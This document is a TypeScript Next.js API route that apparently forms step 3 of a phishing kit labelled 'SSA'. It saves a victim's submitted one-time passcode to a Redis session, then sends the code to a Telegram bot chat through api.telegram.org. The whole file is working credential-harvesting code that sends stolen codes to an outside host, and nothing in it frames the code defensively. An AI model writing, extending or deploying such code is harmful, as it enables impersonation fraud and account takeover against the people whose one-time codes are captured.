import { NextResponse } from 'next/server';
import { Redis } from '@upstash/redis';

const redis = new Redis({
  url: process.env.REDIS_URL || '',
  token: process.env.REDIS_TOKEN || '',
});

export async function POST(request: Request) {
  try {
    const { sessionId, otp1 } = await request.json();

    if (!sessionId || !otp1) {
      return NextResponse.json({ success: false, error: 'Missing fields' }, { status: 400 });
    }

    const sessionRaw = await redis.get(`session:${sessionId}`);
    if (!sessionRaw) {
      return NextResponse.json({ success: false, error: 'Session expired' }, { status: 400 });
    }

    const session = typeof sessionRaw === 'string' ? JSON.parse(sessionRaw) : sessionRaw;
    session.otp1 = otp1;
    session.step = 3;

    await redis.set(`session:${sessionId}`, JSON.stringify(session));

    // Telegram Notification
    const botToken = process.env.TELEGRAM_BOT_TOKEN;
    const chatId = process.env.TELEGRAM_CHAT_ID;

    if (botToken && chatId) {
      const message = `📱 **SSA Step 3 - OTP 1**\n\n🔢 **Code:** ${otp1}`;
      await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chat_id: chatId, text: message, parse_mode: 'Markdown' }),
      });
    }

    return NextResponse.json({ success: true });
  } catch (error) {
    console.error('Redis error on step3:', error);
    return NextResponse.json({ success: false, error: 'Server error' }, { status: 500 });
  }
}
